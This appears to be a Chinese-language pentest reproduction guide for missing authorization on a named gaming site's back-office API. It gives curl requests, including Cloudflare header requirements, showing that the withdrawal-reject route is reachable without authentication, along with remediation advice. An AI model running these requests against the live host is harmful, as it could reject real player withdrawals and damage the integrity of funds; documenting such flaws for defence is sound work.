# 判据与可复现请求

前置（缺一不可）：
- 能访问 bo-api.<主域>；
- 必须带浏览器 UA（Chrome/131 之类），Origin/Referer 必须是 https://bo.<主域>/（其它 Referer 被 Cloudflare 403，约 5667B 拦截页）；
- 直连用 `--noproxy '*'`；
- 判断这类「已过守卫」必须用**形状合法但不存在的 id**，并配一条无 token 的对照路由。

## 1) 三态基线
```bash
# 无 token 基线（期望 403 UnAuthorize 3018）
curl -sk --noproxy '*' -X POST 'https://bo-api.havanafortuna.com/api/v1/settings/withdrawal-limits' \
  -H 'User-Agent: <UA>' -H 'Origin: https://bo.havanafortuna.com' -H 'Referer: https://bo.havanafortuna.com/' \
  -H 'Content-Type: application/json' -d '{}'
```
判读：403/3018 = 守卫拦截；200 {"message":"Success","UpdatedWithdrawalLimitsSettings":{...}} = 已过守卫并落库。

## 2) 受限管理员写 WITHDRAWAL_LIMITS（同值验证，避免改配置）
```bash
curl -sk --noproxy '*' -X POST 'https://bo-api.havanafortuna.com/api/v1/settings/withdrawal-limits' \
  -H 'User-Agent: <UA>' -H 'Origin: https://bo.havanafortuna.com' -H 'Referer: https://bo.havanafortuna.com/' \
  -H 'Authorization: Bearer <adminUserId=2 token>' -H 'Content-Type: application/json' -d '{}'
# → 200 {"data":{"message":"Success","UpdatedWithdrawalLimitsSettings":{"minAmount":100,"maxAmountWithoutRequest":1}}}
curl -sk ... 'https://bo-api.havanafortuna.com/api/v1/settings' -H 'Authorization: Bearer <token>'
# → WITHDRAWAL_LIMITS.updatedAt 变更 = 真实落库；值保持不变（只读边界下的同值重写）
```
注意：invalid 类型 body（如 minAmount 传字符串/对象）对无 token 也回 400 RequestValidationError(1002)，因为该校验先于鉴权；只有形状合法（含 {}）才会触发守卫，无 token 才回 403。用 invalid 值做“无副作用鉴权探针”会误判。

## 3) Support/TicketManagement 写路由
```bash
curl -sk --noproxy '*' -X PUT 'https://bo-api.havanafortuna.com/api/v1/crm/tickets' \
  -H 'Authorization: Bearer <无 Support/TicketManagement 权限的 token>' \
  -H 'Content-Type: application/json' -d '{"ticketId":99999999,"status":"closed"}'
# → 400 {"error":"InvalidTicketId","code":3131} = 已过鉴权进入业务层；用不存在 id，不修改任何工单
```

## 4) 未鉴权 reject 提现（红线：不要用真实 Pending id）
```bash
# 无 Authorization，形状合法的不存在 id → 进入业务层
curl -sk --noproxy '*' -X POST 'https://bo-api.havanafortuna.com/api/v1/wallet/reject/withdrawal' \
  -H 'User-Agent: <UA>' -H 'Origin: https://bo.havanafortuna.com' -H 'Referer: https://bo.havanafortuna.com/' \
  -H 'Content-Type: application/json' -d '{"withdrawalId":99999998}'
# → 400 {"data":{},"errors":{"statusCode":400,"error":"WithdrawRequestNotFound",
#        "message":"Withdrawal request not found.","code":3039}}   ← 鉴权缺失
# 换 88888888 / 99999996 / 99999997 均同一 3039，稳定复现

# 对照组：同控制器 approve 写路由强制鉴权
curl -sk --noproxy '*' -X POST 'https://bo-api.havanafortuna.com/api/v1/wallet/approve/withdrawal' \
  -H 'Content-Type: application/json' -d '{"withdrawalId":99999998}'
# → 403 {"error":"UnAuthorize","code":3018}

# 带 token 行为相同 → 该路由根本不区分身份
curl -sk --noproxy '*' -X POST 'https://bo-api.havanafortuna.com/api/v1/wallet/reject/withdrawal' \
  -H 'Authorization: Bearer <任一 admin token>' \
  -H 'Content-Type: application/json' -d '{"withdrawalId":99999997}'
# → 400 WithdrawRequestNotFound(3039)

# body 校验先于鉴权（探针口径）
curl -sk ... -d '{"withdrawalId":{}}'   # → 400 RequestValidationError(1002) data/withdrawalId must be integer
curl -sk ... -d ''                      # → 400 1002 must have required property 'withdrawalId'
```

判据链：无 token + 合法形状 + 不存在 id → 400/3039（不是 403/3018）即证明该**写路由**匿名可达业务层；approve 同条件 403 则证明是 reject 单点漏挂 Authentication guard，而非全局无鉴权。

影响（推断，未实测）：拿到/猜中真实 Pending 提现单 id（管理端报表、顺序 id）后，匿名可把玩家提现置为 Rejected/Cancelled，构成资金面完整性破坏/可用性 DoS。**红线：勿对真实提现单执行，破坏性验证不在授权范围内。**

常见失败原因：漏 UA 或 Referer/Origin 不对 → Cloudflare 403 假象；用非法类型 body 探针 → 1002 掩盖真实结论；用真实 id → 造成真实状态变更。

修复：写路由按模块 permission（GlobalSettings/Support/TicketManagement/PaymentGateway）+ 操作级 RBAC 校验；reject/withdrawal 补 Authentication guard，审批类写操作加二次 OTP/双人复核。
